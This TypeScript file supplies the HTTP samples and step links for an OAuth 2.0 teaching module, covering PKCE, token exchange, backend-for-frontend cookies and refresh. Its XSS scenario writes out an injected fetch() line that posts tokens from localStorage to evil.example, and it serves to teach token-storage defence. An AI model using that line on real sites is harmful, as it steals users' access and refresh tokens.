import type { MessageCode, StepLinks } from "../../types";

/**
 * Language-free parts of the OAuth 2.0 module text: each step's terms and message, the code of
 * every message, and code used in worked examples. SERVER ONLY (see ../../text.ts).
 * Source: docs/modules/oauth-2.md (approved 2026-12-06).
 *
 * The PKCE verifier and challenge are real (computed with Node's crypto; the command is in the
 * script). Domains, client_id, state, the code and the shortened tokens are illustrative.
 */

const http = (...lines: string[]): MessageCode => ({ language: "http", lines });
const text = (...lines: string[]): MessageCode => ({ language: "text", lines });

const ACCOUNTS = "Host: accounts.shop.example";
const API = "Host: api.shop.example";
const TRACKER = "Host: pricetracker.example";
const FORM = "Content-Type: application/x-www-form-urlencoded";
const JSON_TYPE = "Content-Type: application/json";

const VERIFIER = "iyqwonIq4zyDwD1Oz9t11D1cZPHYkfoFJhW04-dXlCk";
const CHALLENGE = "ZcSWdvQgvMFZIMChtZcIFsJQHBStVl3Dy3abep3R-ks";
const STATE = "wZwQ6UWeUwb38kbsA5g_AA";
const CODE = "SplxlOBeZQQYbYS6WxSbIA";
const REDIRECT = "https%3A%2F%2Fpricetracker.example%2Fcallback";
const COOKIE = "__Host-Http-session=6f1c…";
const ORDERS = '{"orders": [{"id": 1042, "item": "Kettle", "price": 4999}, …]}';

const ok = (...lines: string[]) => http("HTTP/1.1 200 OK", ...lines);
const getOrders = (...headers: string[]) => http("GET /orders HTTP/1.1", API, ...headers);
const tokens = (access: string, refresh: string, scope = true) =>
  ok(
    JSON_TYPE,
    "Cache-Control: no-store",
    "",
    `{"access_token": "${access}", "token_type": "Bearer", "expires_in": 600,`,
    ` "refresh_token": "${refresh}"${scope ? ', "scope": "orders:read"' : ""}}`,
  );

export const messages: Readonly<Record<string, MessageCode>> = {
  // Step 1: delegation
  "orders-no-token": getOrders(),
  "401-no-token": http("HTTP/1.1 401 Unauthorized", "WWW-Authenticate: Bearer"),
  // Step 2: off to Shop Accounts
  "authorize-request": http(
    "GET /authorize?response_type=code",
    "    &client_id=price-tracker",
    `    &redirect_uri=${REDIRECT}`,
    "    &scope=orders%3Aread",
    `    &state=${STATE}`,
    `    &code_challenge=${CHALLENGE}`,
    "    &code_challenge_method=S256 HTTP/1.1",
    ACCOUNTS,
  ),
  // Step 3: log in and say yes
  "login-page": ok(
    "Content-Type: text/html",
    "",
    "Sign in to Shop Accounts",
    "Price Tracker wants to: read your order history (orders:read)",
  ),
  "login-allow": http("POST /authorize/consent HTTP/1.1", ACCOUNTS, FORM, "", "decision=allow"),
  // Step 4: the code comes back
  "redirect-code": http(
    "HTTP/1.1 302 Found",
    `Location: https://pricetracker.example/callback?code=${CODE}&state=${STATE}`,
  ),
  // Step 5: swap the code for tokens
  "token-request": http(
    "POST /token HTTP/1.1",
    ACCOUNTS,
    FORM,
    "",
    `grant_type=authorization_code&code=${CODE}`,
    "&client_id=price-tracker",
    `&redirect_uri=${REDIRECT}`,
    `&code_verifier=${VERIFIER}`,
  ),
  "token-response": tokens("at_8Qm…", "rt_1…"),
  // Step 6: call the API
  "orders-bearer": getOrders("Authorization: Bearer at_8Qm…"),
  "orders-200": ok(JSON_TYPE, "", ORDERS),
  // Step 7: where the tokens live
  "bff-login": http("GET /bff/login HTTP/1.1", TRACKER),
  "bff-token-request": http(
    "POST /token HTTP/1.1",
    ACCOUNTS,
    "Authorization: Basic cHJpY2UtdHJhY2tlci1iZmY6…",
    FORM,
    "",
    `grant_type=authorization_code&code=${CODE}`,
    "&redirect_uri=https%3A%2F%2Fpricetracker.example%2Fbff%2Fcallback",
    "&code_verifier=…",
  ),
  "bff-token-response": tokens("at_8Qm…", "rt_1…"),
  "set-cookie": http(
    "HTTP/1.1 302 Found",
    "Location: /",
    `Set-Cookie: ${COOKIE}; Secure; HttpOnly; SameSite=Strict; Path=/`,
  ),
  "bff-orders": http("GET /bff/orders HTTP/1.1", TRACKER, `Cookie: ${COOKIE}`),
  "bff-orders-bearer": getOrders("Authorization: Bearer at_8Qm…"),
  "orders-200-bff": ok(JSON_TYPE, "", ORDERS, "(no token: the page never sees one)"),
  // Step 8: expiry and refresh
  "401-expired": http(
    "HTTP/1.1 401 Unauthorized",
    'WWW-Authenticate: Bearer error="invalid_token",',
    '  error_description="The access token expired"',
  ),
  "refresh-request": http(
    "POST /token HTTP/1.1",
    ACCOUNTS,
    "Authorization: Basic cHJpY2UtdHJhY2tlci1iZmY6…",
    FORM,
    "",
    "grant_type=refresh_token&refresh_token=rt_1…",
  ),
  "refresh-response": tokens("at_Zp2…", "rt_2…", false),
  "bff-orders-new": getOrders("Authorization: Bearer at_Zp2…"),
  // Scenario: a stolen authorization code
  "code-leaked": text(
    `https://pricetracker.example/callback?code=${CODE}&state=…`,
    "(from browser history, a log or a Referer header)",
  ),
  "stolen-code-request": http(
    "POST /token HTTP/1.1",
    ACCOUNTS,
    FORM,
    "",
    `grant_type=authorization_code&code=${CODE}`,
    "&client_id=price-tracker",
    `&redirect_uri=${REDIRECT}`,
    "(no code_verifier)",
  ),
  "invalid-grant": http(
    "HTTP/1.1 400 Bad Request",
    JSON_TYPE,
    "Cache-Control: no-store",
    "",
    '{"error": "invalid_grant"}',
  ),
  // Scenario: token in localStorage meets XSS
  exfiltrate: text(
    "// injected script, running in the page",
    'fetch("https://evil.example/c", { method: "POST",',
    '  body: localStorage.getItem("tokens") })',
    '// {"access_token": "at_8Qm…", "refresh_token": "rt_1…"}',
  ),
  "stolen-bearer": getOrders("Authorization: Bearer at_8Qm…   (sent from evil.example)"),
};

/** Code in the worked examples (the same in every language). */
export const exampleCode = {
  noToken: [
    "GET /orders HTTP/1.1",
    API,
    "",
    "HTTP/1.1 401 Unauthorized",
    "WWW-Authenticate: Bearer",
  ],
  authorize: [
    "GET /authorize?response_type=code",
    "    &client_id=price-tracker",
    `    &redirect_uri=${REDIRECT}`,
    "    &scope=orders%3Aread",
    `    &state=${STATE}`,
    `    &code_challenge=${CHALLENGE}`,
    "    &code_challenge_method=S256 HTTP/1.1",
    ACCOUNTS,
  ],
  consent: [
    "Price Tracker (pricetracker.example) wants to:",
    "  ✓ Read your order history          orders:read",
    "[ Deny ]  [ Allow ]",
  ],
  callback: [
    "HTTP/1.1 302 Found",
    `Location: https://pricetracker.example/callback?code=${CODE}&state=${STATE}`,
  ],
  token: [
    "POST /token HTTP/1.1",
    ACCOUNTS,
    FORM,
    "",
    `grant_type=authorization_code&code=${CODE}`,
    "&client_id=price-tracker",
    `&redirect_uri=${REDIRECT}`,
    `&code_verifier=${VERIFIER}`,
    "",
    "HTTP/1.1 200 OK",
    JSON_TYPE,
    "Cache-Control: no-store",
    "",
    '{"access_token": "at_8Qm…", "token_type": "Bearer", "expires_in": 600,',
    ' "refresh_token": "rt_1…", "scope": "orders:read"}',
  ],
  api: [
    "GET /orders HTTP/1.1",
    API,
    "Authorization: Bearer at_8Qm…",
    "",
    "HTTP/1.1 200 OK",
    JSON_TYPE,
    "",
    ORDERS,
  ],
  bff: [
    "HTTP/1.1 302 Found",
    "Location: /",
    `Set-Cookie: ${COOKIE}; Secure; HttpOnly; SameSite=Strict; Path=/`,
    "",
    "GET /bff/orders HTTP/1.1",
    TRACKER,
    `Cookie: ${COOKIE}`,
  ],
  refresh: [
    "POST /token HTTP/1.1",
    ACCOUNTS,
    "Authorization: Basic cHJpY2UtdHJhY2tlci1iZmY6…",
    FORM,
    "",
    "grant_type=refresh_token&refresh_token=rt_1…",
    "",
    "HTTP/1.1 200 OK",
    "Cache-Control: no-store",
    "",
    '{"access_token": "at_Zp2…", "token_type": "Bearer", "expires_in": 600,',
    ' "refresh_token": "rt_2…"}',
  ],
  stolenCode: [
    "POST /token HTTP/1.1",
    ACCOUNTS,
    FORM,
    "",
    `grant_type=authorization_code&code=${CODE}&client_id=price-tracker`,
    "(no code_verifier)",
    "",
    "HTTP/1.1 400 Bad Request",
    '{"error": "invalid_grant"}',
  ],
  xss: [
    "// The app",
    'localStorage.setItem("tokens", JSON.stringify(tokens));',
    "",
    "// An injected script: same origin, same rights",
    'fetch("https://evil.example/c", { method: "POST", body: localStorage.getItem("tokens") });',
  ],
} as const;

export const steps: Readonly<Record<string, StepLinks>> = {
  // Main path
  delegation: {
    terms: [
      "oauth",
      "resource-owner",
      "client",
      "authorization-server",
      "resource-server",
      "scope",
    ],
    message: "401-no-token",
  },
  authorize: {
    terms: ["code-flow", "pkce", "code-verifier", "code-challenge", "redirect-uri", "state"],
    message: "authorize-request",
  },
  consent: { terms: ["consent"], message: "login-page" },
  callback: { terms: ["authorization-code", "csrf-oauth"], message: "redirect-code" },
  "token-exchange": {
    terms: [
      "token-endpoint",
      "access-token",
      "refresh-token",
      "public-client",
      "confidential-client",
    ],
    message: "token-request",
  },
  "call-api": { terms: ["bearer-token", "audience"], message: "orders-bearer" },
  "where-tokens-live": {
    terms: ["bff-oauth", "token-mediating", "httponly-cookie"],
    message: "set-cookie",
  },
  refresh: {
    terms: ["token-expiry", "rotation", "implicit-grant", "password-grant"],
    message: "refresh-response",
  },
  // Scenario: a stolen authorization code
  "code-without-verifier": { terms: ["authorization-code", "pkce"], message: "invalid-grant" },
  // Scenario: token in localStorage meets XSS
  "token-exfiltrated": { terms: ["bearer-token", "bff-oauth"], message: "exfiltrate" },
};
